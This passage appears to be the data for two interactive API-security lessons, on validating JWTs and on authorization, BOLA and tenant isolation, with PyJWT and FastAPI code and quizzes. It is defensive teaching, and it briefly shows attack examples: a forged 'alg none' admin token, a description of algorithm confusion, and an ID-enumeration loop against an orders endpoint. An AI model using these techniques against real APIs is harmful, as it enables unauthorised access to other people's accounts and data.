  learn: ['Read a JWT’s header, payload and signature', 'Validate a JWT fully: signature, algorithm, issuer, audience, expiry', 'Choose asymmetric signing (RS256/ES256) and publish keys via JWKS', 'Rotate signing keys with kid', 'Avoid classic JWT vulnerabilities (alg none, key confusion, long expiry)', 'Know what not to put in a JWT, and when opaque tokens are better'],
  met: ['Auth calls per request', 'Forgeable', 'Data exposed', 'Revocation delay'],
  nodes: {
    as: { x: 140, y: 120, l: 'Auth server', i: 'lock', w: 170, sub: 'signs (private key)' },
    jwks: { k: 'doc', x: 140, y: 380, l: 'JWKS', i: 'key', w: 160, h: 72, sub: 'public keys' },
    cli: { x: 420, y: 240, l: 'Client', i: 'chat', w: 140 },
    a: { x: 720, y: 140, l: 'Orders API', i: 'server', w: 170, sub: 'verifies locally' },
    b: { x: 720, y: 340, l: 'Riders API', i: 'server', w: 170, sub: 'verifies locally' },
    tok: { k: 'text', x: 480, y: 470, w: 760, l: 'TOKEN', t: 'eyJhbGciOiJSUzI1NiIsImtpZCI6IjIwMjYtMTEifQ . eyJzdWIiOiJjdXNfNyIs… . SflKxwRJSMeKKF2QT4fw…' },
  },
  steps: [
    { tag: 'SETUP', n: 'Checking tokens', h: 'Every API asking the auth server "is this token valid?"',
      p: ['With opaque tokens, every API must call the auth server on every request to check the token (introspection). At 20,000 requests per second across 15 services, the auth server becomes a bottleneck and a single point of failure, and adds latency to every call.', 'A **JSON Web Token (JWT)** is a self-contained token: it carries its own claims (who, what scopes, until when) and a cryptographic signature. Any service with the right public key can verify it locally, without a network call.', 'That’s powerful, and JWTs have a long history of being implemented insecurely. This lesson covers both.'],
      c: ['key', 'A JWT is a signed set of claims. Verification is local: check the signature and the claims, no call to the issuer.'],
      show: ['as', 'cli', 'a', 'b', 'tok'], f: [['as', 'cli', 'acc2', 'token'], ['cli', 'a', 'acc2'], ['cli', 'b', 'acc2'], ['a', 'as', 'bad', 'introspect each call'], ['b', 'as', 'bad', 'introspect each call']], m: ['!1', '—', '—', 'instant'] },
    { tag: 'CONCEPT', n: 'Structure', h: 'Three base64url parts: header, payload, signature',
      p: ['A JWT is `header.payload.signature`, each part base64url-encoded. The **header** says how it’s signed: `{"alg":"RS256","typ":"JWT","kid":"2026-11"}`. The **payload** holds **claims**: `{"iss":"https://auth.foodapp.example","sub":"cus_7","aud":"orders-api","exp":1796083800,"iat":1796083200,"scope":"orders:read orders:write"}`.', 'The **signature** is computed over the first two parts with the issuer’s key. Change one character of the payload and the signature no longer verifies.', 'Crucially, the payload is only **encoded, not encrypted**. Anyone holding the token can decode and read it.'],
      c: ['warn', 'JWT payloads are readable by anyone. Never put secrets or sensitive personal data in them.'],
      o: { tok: { s: 'acc', t: 'header:  {"alg":"RS256","kid":"2026-11"}\npayload: {"iss":"https://auth.foodapp.example","sub":"cus_7","aud":"orders-api",\n          "exp":1796083800,"scope":"orders:read orders:write"}\nsignature: RS256(header.payload, private key)' } }, m: ['1', '—', '!readable', 'instant'] },
    { tag: 'SOLUTION', n: 'Asymmetric + JWKS', h: 'Sign with a private key, verify with public keys',
      p: ['Use **asymmetric** signatures: RS256 (RSA) or ES256 (ECDSA). The auth server signs with a private key that never leaves it; APIs verify with the public key. A compromised API can’t mint tokens.', 'The auth server publishes its public keys as a **JWKS** (JSON Web Key Set) at a well-known URL, e.g. `https://auth.foodapp.example/.well-known/jwks.json`. APIs fetch and cache it, choosing the key by the token’s `kid` header.', 'With symmetric HS256, every verifier holds the same secret that can also create tokens, so any one of 15 services leaking it compromises all of them.'],
      c: ['key', 'Prefer RS256/ES256 with JWKS. HS256 means every verifier can also forge tokens.'],
      add: ['jwks'], o: { a: { s: 'good' }, b: { s: 'good' } }, f: [['as', 'jwks', 'acc2', 'publish public keys'], ['jwks', 'a', 'acc2', 'cached'], ['jwks', 'b', 'acc2', 'cached'], ['cli', 'a', 'good', 'JWT'], ['cli', 'b', 'good', 'JWT']], d: ['- Per-request introspection', '+ Local verification via JWKS'], m: ['+0', 'no', 'readable', 'up to exp'] },
    { tag: 'PROBLEM', n: 'alg none', h: 'Problem: trusting the token’s own header',
      p: ['A homegrown verifier reads `alg` from the token header and uses whatever it says. An attacker sends a token with `"alg":"none"` and no signature, and the library accepts it: anyone can be anyone.', 'A subtler variant, **algorithm confusion**: the API expects RS256 but the library also supports HS256. The attacker signs a token with HS256 using the API’s *public* key (which is public) as the HMAC secret, and a naive library verifies it with that same public key.', 'Both attacks have affected real libraries. The root cause is letting the token choose how it should be verified.'],
      c: ['warn', 'Never let the token decide the algorithm. Configure the expected algorithm(s) on the server and reject everything else, including "none".'],
      o: { tok: { s: 'bad', t: '{"alg":"none"}.{"sub":"admin","scope":"*"}.   ← accepted by naive verifier ✗' }, a: { s: 'bad', badge: 'FORGED' } }, f: [['cli', 'a', 'bad', 'forged token']], m: ['0', '!yes', 'readable', 'up to exp'] },
    { tag: 'SOLUTION', n: 'Full validation', h: 'Solution: validate everything, every time',
      p: ['Use a well-maintained library and configure it strictly. Check: the **signature** with a key from your issuer’s JWKS; the **algorithm** is in your allowlist (e.g. only RS256); **`iss`** equals your auth server; **`aud`** contains this API (so a token for the Riders API can’t be used on Payments); **`exp`** is in the future and **`nbf`/`iat`** are sane, with a small clock-skew allowance (≈30–60 s).', 'Then authorise using claims: scopes, roles, tenant. Reject tokens with unexpected `typ`, missing claims or excessive lifetime.', 'Any failure returns `401` with `WWW-Authenticate: Bearer error="invalid_token"` and no detail about *which* check failed.'],
      c: ['key', 'Signature + alg allowlist + iss + aud + exp (+ nbf). Skip any one and the token can be abused.'],
      o: { a: { s: 'good', badge: null }, tok: { s: 'good', t: 'verify(token, jwks, algorithms=["RS256"],\n       issuer="https://auth.foodapp.example", audience="orders-api", leeway=30)' } }, f: [['cli', 'a', 'good'], ['cli', 'b', 'good'], ['jwks', 'a', 'acc2'], ['jwks', 'b', 'acc2']], d: ['+ alg allowlist', '+ iss, aud, exp checks'], m: ['0', '+no', 'readable', 'up to exp'] },
    { tag: 'SOLUTION', n: 'Key rotation', h: 'Rotating signing keys with kid',
      p: ['Signing keys must be rotatable, both on schedule and after a suspected compromise. The JWKS contains several keys, each with a `kid`. To rotate: publish the new public key in the JWKS first, wait for caches to pick it up, start signing with the new key, and remove the old key after the longest token lifetime has passed.', 'Verifiers cache the JWKS (respecting cache headers) and refetch when they see an unknown `kid`, with rate limiting so attackers can’t force constant refetches.', 'Rotation is then routine, not an emergency procedure.'],
      c: ['tip', 'Publish before you sign; remove after the last token signed with the old key has expired.'],
      o: { jwks: { sub: 'kid 2026-11, 2026-12', badge: 'ROTATING' }, tok: { t: 'header kid: "2026-12" → verifier refetches JWKS once → OK' } }, f: [['as', 'jwks', 'acc2', 'add new key'], ['jwks', 'a', 'acc2'], ['jwks', 'b', 'acc2']], m: ['0', 'no', 'readable', 'up to exp'] },
    { tag: 'TRADE-OFF', n: 'Revocation', h: 'Trade-off: you can’t easily un-sign a JWT',
      p: ['Local verification means the API never asks "has this token been revoked?". A JWT stays valid until `exp`, even after logout or account suspension.', 'Mitigations: keep access-token lifetimes short (5–15 minutes) and revoke refresh tokens; for high-risk cases, keep a small **denylist** of revoked token IDs (`jti`) or a per-user "tokens issued before" timestamp in a fast shared cache; or use opaque tokens with introspection for the most sensitive APIs.', 'Also keep JWTs small: every claim is sent on every request. Put an ID in the token and look up rich user data server-side.'],
      c: ['key', 'JWTs trade instant revocation for local verification. Short lifetimes make that trade acceptable.'],
      table: [['', 'JWT (self-contained)', 'Opaque + introspection'], ['Verification', 'Local, fast', 'Network call per request (cacheable)'], ['Revocation', 'At expiry (or denylist)', 'Immediate'], ['Readable by client', 'Yes (payload)', 'No'], ['Size', 'Hundreds of bytes+', 'Small'], ['Best for', 'High-volume internal APIs', 'Sensitive or third-party-facing APIs']],
      o: { jwks: { badge: null } }, m: ['0', 'no', 'readable', '+≤10 min'] },
    { tag: 'CASE', n: 'Too much in token', h: 'Case: the JWT that carried an address',
      p: ['To save a database call, a team put the customer’s phone number, email, home address and loyalty tier into the access token. Tokens were logged by a debugging proxy, pasted into support tickets, and stored by a third-party analytics SDK that recorded request headers.', 'All of that personal data was readable by anyone who saw a token, without needing to verify anything. The fix: claims limited to `sub`, `scope`, `aud`, `iss`, `exp`, `iat`, `jti` and a tenant ID; everything else looked up by `sub` when needed (and cached).', 'Smaller tokens also cut request overhead on every call.'],
      c: ['warn', 'Treat JWT contents as public. Minimal claims: identity, scopes, audience, timing.'],
      o: { tok: { s: 'bad', t: '{"sub":"cus_7","phone":"+9198…","email":"…","address":"12 MG Road…"}  ✗' } }, m: ['0', 'no', '!PII', '≤10 min'] },
    { tag: 'RECAP', n: 'Recap', h: 'Recap: JWTs',
      table: [['Do', 'Don’t'], ['RS256/ES256 + JWKS with kid', 'HS256 shared across many services'], ['Allowlist the algorithm', 'Trust the token’s alg header / accept none'], ['Check iss, aud, exp, nbf', 'Only check the signature'], ['Short lifetimes + refresh', 'Day-long access tokens'], ['Minimal claims', 'Personal data or secrets in the payload'], ['Use a vetted library', 'Write your own parser']],
      c: ['key', 'A JWT is only as secure as its validation. Verify strictly, keep it short-lived, keep it small.'],
      o: { tok: { s: 'good', t: '{"iss":"…","sub":"cus_7","aud":"orders-api","exp":…,"scope":"orders:read"}' }, a: { s: 'good' }, b: { s: 'good' } }, f: [['as', 'jwks', 'acc2'], ['jwks', 'a', 'acc2'], ['jwks', 'b', 'acc2'], ['cli', 'a', 'good'], ['cli', 'b', 'good']], m: ['+0', '+no', '+minimal', '+≤10 min'] },
  ],
  code: { title: 'PYTHON (PyJWT)', src: `import jwt
from jwt import PyJWKClient

jwks = PyJWKClient("https://auth.foodapp.example/.well-known/jwks.json")   # caches keys

def verify(token: str) -> dict:
    key = jwks.get_signing_key_from_jwt(token).key          # chosen by 'kid'
    claims = jwt.decode(
        token, key,
        algorithms=["RS256"],                               # allowlist: never 'none', never HS*
        issuer="https://auth.foodapp.example",
        audience="orders-api",
        leeway=30,                                          # clock skew, seconds
        options={"require": ["exp", "iat", "iss", "aud", "sub"]},
    )
    return claims                                           # then check claims["scope"]` },
  quiz: [
    ['Is a JWT payload encrypted?', ['Yes, always', 'No, it is base64url-encoded and readable by anyone', 'Only with RS256'], 1, 'Signed, not encrypted (unless you use JWE).'],
    ['Why check the aud claim?', ['To check expiry', 'So a token issued for another API can’t be used on this one', 'To pick the key'], 1, 'Audience restricts where a token is valid.'],
    ['Main defence against the "alg: none" attack?', ['Longer tokens', 'Configure an algorithm allowlist on the server', 'Use HTTPS'], 1, 'Never let the token choose how it’s verified.'],
  ],
},

'authorization': {
  min: 14,
  learn: ['Separate authentication (who) from authorization (what)', 'Prevent Broken Object Level Authorization (BOLA/IDOR) with ownership checks', 'Use scopes for what an app may do, and roles for what a user may do', 'Implement multi-tenant isolation', 'Centralise authorization decisions and test them', 'Choose RBAC, ABAC or relationship-based models'],
  met: ['Other users’ data exposed', 'Checks per endpoint', 'Policy places', 'Tests'],
  nodes: {
    u: { k: 'user', x: 90, y: 240, l: 'Customer cus_7', n: 1 },
    api: { x: 330, y: 240, l: 'Orders API', i: 'server', w: 170, sub: 'token valid ✓' },
    pol: { x: 600, y: 120, l: 'Policy layer', i: 'shield', w: 180, sub: 'can(user, action, resource)' },
    db: { k: 'db', x: 600, y: 360, l: 'Orders', i: 'db', w: 160, h: 70 },
    o7: { x: 870, y: 280, l: 'ord_4411', i: 'doc', w: 150, sub: 'owner cus_7' },
    o9: { x: 870, y: 420, l: 'ord_4412', i: 'doc', w: 150, sub: 'owner cus_9' },
    req: { k: 'text', x: 330, y: 450, w: 420, l: 'REQUEST', t: 'GET /v1/orders/ord_4412\nAuthorization: Bearer (cus_7)' },
  },
  steps: [
    { tag: 'SETUP', n: 'Valid token', h: 'A valid token is not permission',
      p: ['Customer `cus_7` is signed in with a perfectly valid access token. They request `GET /v1/orders/ord_4412`. The API verifies the token: signature good, not expired, scope `orders:read`. It loads order 4412 and returns it.', 'Order 4412 belongs to customer `cus_9`. The response contains their name, phone number and home address.', '**Authentication** answered "who is this?" correctly. Nobody asked the **authorization** question: "may *this* user read *this* order?"'],
      c: ['key', 'Authentication = who you are. Authorization = what you may do, **to which specific object**. Passing the first says nothing about the second.'],
      show: ['u', 'api', 'db', 'o7', 'o9', 'req'], o: { o9: { s: 'bad', badge: 'LEAKED' } }, f: [['u', 'api', 'acc2', 'GET ord_4412'], ['api', 'db', 'acc2'], ['db', 'o9', 'bad'], ['api', 'u', 'bad', 'cus_9’s data']], m: ['!yes', '!0', '—', '0'] },
    { tag: 'PROBLEM', n: 'BOLA', h: 'Problem: BOLA, the #1 API vulnerability',
      p: ['This bug is called **Broken Object Level Authorization (BOLA)**, also known as IDOR (insecure direct object reference). It’s number one in the OWASP API Security Top 10 because it’s so common: an endpoint takes an object ID from the client and doesn’t check that the caller is allowed to access that object.', 'Attackers find it trivially: change `4411` to `4412`, `4413`… in a loop. With sequential IDs, they can download every order on the platform in an afternoon. Opaque IDs make guessing harder but don’t fix the bug: IDs leak through links, logs and shared URLs.', 'It appears in reads, updates (`PATCH /v1/addresses/{id}`) and deletes, in nested routes (`/restaurants/{id}/payouts`) and in less obvious places like file downloads.'],
      c: ['warn', 'Every endpoint that accepts an object ID must check the caller’s right to **that object**. Unguessable IDs are not access control.'],
      o: { req: { s: 'bad', t: 'for id in 4400..9999: GET /v1/orders/{id}  → 200 × 5,600' } }, f: [['u', 'api', 'bad', 'enumerate ids'], ['api', 'db', 'bad']], m: ['!5,600 orders', '0', 'scattered', '0'] },
    { tag: 'SOLUTION', n: 'Ownership check', h: 'Solution: check ownership on every object',
      p: ['The handler must check the relationship between the caller and the object: `order.customer_id == token.sub`. If not, return `404` (to avoid confirming the order exists, see module 2) or `403`.', 'Better still, **scope the query** so other users’ objects can’t even be loaded: `SELECT … FROM orders WHERE id = $1 AND customer_id = $2`. A missing row simply means "not found for you". Repositories that always require the caller (`orders.get_for(user, id)`) make the safe path the easy path.', '`/v1/me/orders` routes help too: the ID of the user comes from the token, never from the URL.'],
      c: ['key', 'Load objects **through the caller**: `get_for(user, id)`, never `get(id)` followed by an optional check.'],
      add: ['pol'], o: { o9: { s: 'dim', badge: null }, req: { s: 'good', t: 'SELECT … WHERE id = $1 AND customer_id = $2\nGET /v1/orders/ord_4412 (as cus_7) → 404' } }, f: [['u', 'api', 'acc2'], ['api', 'pol', 'acc2', 'can read?'], ['api', 'db', 'good', 'scoped query'], ['db', 'o7', 'good', 'own orders only']], d: ['+ Ownership check / scoped queries', '+ 404 for others’ objects'], m: ['+0', '1 / endpoint', 'scattered', '0'] },
    { tag: 'CONCEPT', n: 'Scopes vs roles', h: 'Scopes, roles and ownership: three different questions',
      p: ['**Scopes** (from OAuth) limit what an *application* may do on the user’s behalf: TrackMyFood has `orders:read`, so even the user’s own orders can’t be modified through it. **Roles** describe what a *user* may do: customer, restaurant staff, restaurant manager, support agent, admin.', '**Ownership/relationships** decide which *objects* those permissions apply to: a restaurant manager may issue refunds, but only for orders at *their* restaurant.', 'A request is allowed only when all three agree: the app’s scope allows the action, the user’s role allows the action, and the user has the right relationship to the object.'],
      c: ['key', 'Allowed = scope (app may) ∧ role (user may) ∧ relationship (to this object).'],
      table: [['Question', 'Mechanism', 'Example'], ['What may this app do?', 'OAuth scopes', 'orders:read only'], ['What may this user do?', 'Roles / permissions', 'manager can refund'], ['To which objects?', 'Ownership / tenancy', 'only orders at rst_42']],
      m: ['0', '1 / endpoint', 'scattered', '0'] },
    { tag: 'PROBLEM', n: 'Scattered checks', h: 'Problem: 140 endpoints, 140 hand-written checks',
      p: ['Authorization logic is sprinkled through handlers: `if user.role == "manager" and order.restaurant_id in user.restaurants`. Some endpoints check roles but not ownership; one checks ownership on GET but not on PATCH; a new endpoint written by an intern checks nothing.', 'Nobody can answer "who can refund an order?" without reading all the code. Security review is slow and gaps are inevitable.', 'Function-level authorization failures (OWASP API5), like a customer calling an admin endpoint because only the UI hid it, come from the same scattering.'],
      c: ['warn', 'Authorization rules scattered across handlers drift apart. The missing check is always in the endpoint nobody reviewed.'],
      o: { pol: { s: 'bad', sub: 'scattered in handlers' }, req: { s: 'bad', t: 'GET  /orders/{id}: owner check ✓\nPATCH /orders/{id}: owner check ✗\nPOST /admin/refunds: role check ✗ (UI hides it)' } }, m: ['!PATCH leak', '140', '!140', '0'] },
    { tag: 'SOLUTION', n: 'Central policy', h: 'Solution: centralise policy, enforce by default',
      p: ['Put decisions in one **policy layer**: `can(user, "refund", order)`, implemented in one module (or a policy engine like OPA or Cedar). Handlers call it; the rules live in one readable place: "managers can refund orders of restaurants they manage, up to ₹5,000; support agents up to ₹2,000; customers never".', 'Make the framework **deny by default**: every route must declare its required permission, and a route without one fails startup or CI. Admin APIs live behind separate routing and stronger authentication.', 'Now "who can refund?" has one answer, and adding a new endpoint without a policy is impossible.'],
      c: ['key', 'One policy layer, deny by default, every route declares its permission.'],
      o: { pol: { s: 'good', sub: 'can(user, action, resource)' }, req: { s: 'good', t: '@requires("orders:refund")  → policy: manager of order.restaurant_id ∧ amount ≤ 5000' } }, f: [['u', 'api', 'acc2'], ['api', 'pol', 'good', 'every request'], ['api', 'db', 'good']], d: ['+ Central policy module', '+ Deny-by-default routes'], m: ['0', '+1 call', '+1', '0'] },
    { tag: 'CONCEPT', n: 'Multi-tenancy', h: 'Tenant isolation for restaurants',
      p: ['Restaurants are **tenants**: each chain must never see another’s orders, menus or payouts. Tenant isolation is BOLA at a larger scale, where one missing filter leaks a whole business’s data.', 'Put the tenant ID in the token (or derive it from the user), and apply it automatically at the data layer: a repository that always adds `WHERE tenant_id = :t`, or database row-level security policies that enforce it even if application code forgets.', 'Include the tenant in cache keys, search queries, file paths and background jobs too; leaks often happen in the places that aren’t SQL.'],
      c: ['tip', 'Enforce tenancy in the data layer (scoped repositories or row-level security), not in each handler.'],
      o: { u: { l: 'Manager @ rst_42' }, o7: { l: 'rst_42 orders', sub: 'tenant rst_42' }, o9: { l: 'rst_77 orders', sub: 'tenant rst_77', s: 'dim' }, req: { s: '', t: 'ALTER TABLE orders ENABLE ROW LEVEL SECURITY;\nCREATE POLICY tenant ON orders USING (tenant_id = current_setting(\'app.tenant\'));' } }, f: [['api', 'db', 'good', 'tenant = rst_42'], ['db', 'o7', 'good']], m: ['0', '1 call', '1', '0'] },
    { tag: 'SOLUTION', n: 'Test it', h: 'Test authorization like a feature',
      p: ['Write an **authorization matrix**: for each endpoint and each role (anonymous, customer, other customer, restaurant staff, other restaurant’s manager, support, admin), the expected result (200 / 403 / 404). Generate tests from the matrix and run them in CI.', 'The most valuable tests are the negative ones: "customer B gets 404 on customer A’s order", "manager of rst_77 gets 404 on rst_42’s payouts", "PATCH with another user’s address ID fails".', 'Add the same checks to API security scans and pen-tests, and log authorization denials so unusual patterns (one user hitting thousands of 404s) trigger alerts.'],
      c: ['key', 'Every endpoint × every role, including "other user of the same role". Negative tests catch BOLA.'],
      o: { req: { s: 'good', t: 'matrix: 140 endpoints × 7 actors = 980 tests\ncus_7 → GET ord_4412 (cus_9) → expect 404 ✓' } }, m: ['+0', '1 call', '1', '+980'] },
    { tag: 'TRADE-OFF', n: 'Models', h: 'Trade-off: RBAC, ABAC or relationships?',
      p: ['**RBAC** (role-based): permissions attach to roles (manager → refund). Simple and auditable, but it struggles with conditions ("only up to ₹5,000", "only during business hours").', '**ABAC** (attribute-based): rules over attributes of user, resource and context (`user.restaurant_id == order.restaurant_id && amount <= user.refund_limit`). Flexible, but rules need care and testing. **ReBAC** (relationship-based, as in Google’s Zanzibar and its open-source descendants): permissions derive from a graph of relationships (user → manages → restaurant → owns → order). Great for sharing and hierarchies.', 'Most APIs combine coarse RBAC with ownership/attribute checks, centralised in a policy layer.'],
      c: ['tip', 'Start with roles + ownership in one policy module; adopt a policy engine when rules outgrow plain code.'],
      table: [['Model', 'Good at', 'Struggles with'], ['RBAC', 'Simple, auditable roles', 'Conditions, per-object rules'], ['ABAC', 'Rich conditions', 'Complexity, explainability'], ['ReBAC', 'Sharing, hierarchies, orgs', 'Needs relationship store']] },
    { tag: 'RECAP', n: 'Recap', h: 'Recap: authorization',
      table: [['Practice', 'Prevents'], ['Load objects through the caller (scoped queries)', 'BOLA / IDOR'], ['404 for others’ objects', 'Existence leaks'], ['Scopes ∧ roles ∧ relationships', 'Over-privileged apps and users'], ['Central policy, deny by default', 'Forgotten checks'], ['Tenant isolation in data layer (RLS)', 'Cross-tenant leaks'], ['Authorization matrix tests', 'Regressions']],
      c: ['key', 'For every request ask: may *this* caller, through *this* app, do *this* action to *this* object? Answer it in one place.'],
      o: { u: { l: 'Customer cus_7' }, o7: { l: 'ord_4411', sub: 'owner cus_7' }, o9: { l: 'ord_4412', sub: 'owner cus_9', s: 'dim' }, req: { s: 'good', t: 'GET /v1/orders/ord_4412 (as cus_7) → 404' } }, f: [['u', 'api', 'acc2'], ['api', 'pol', 'good'], ['api', 'db', 'good'], ['db', 'o7', 'good']], m: ['+0', '+1 call', '+1', '+980'] },
  ],
  code: { title: 'FASTAPI', src: `class Policy:
    def can(self, user, action, order) -> bool:
        if action == "read":
            return order.customer_id == user.id or user.manages(order.restaurant_id) or user.is_support
        if action == "refund":
            if user.manages(order.restaurant_id): return order.total <= Decimal("5000")
            return user.is_support and order.total <= Decimal("2000")
        return False                                       # deny by default

policy = Policy()

@app.get("/v1/orders/{oid}")
def get_order(oid: str, user=Depends(current_user)):
    require_scope(user.token, "orders:read")               # what the app may do
    order = orders.get_in_tenant(user.tenant_id, oid)       # tenant-scoped load
    if not order or not policy.can(user, "read", order):    # what this user may do to THIS order
        raise ApiProblem(404, "order-not-found", "Order not found")
    return to_out(order)` },
  quiz: [
    ['A valid token for cus_7 fetches cus_9’s order. What failed?', ['Authentication', 'Object-level authorization (BOLA)', 'TLS'], 1, 'The token was valid; the ownership check was missing.'],
    ['Do random, unguessable IDs fix BOLA?', ['Yes', 'No, IDs leak; you still need ownership checks', 'Only with HTTPS'], 1, 'Obscurity is not access control.'],
    ['An app has orders:read, and the user is a manager who can refund. Can the app issue refunds?', ['Yes, the user can', 'No, the app’s scope doesn’t allow it', 'Only on weekends'], 1, 'Scopes limit what the app may do on the user’s behalf.'],
  ],
},
};
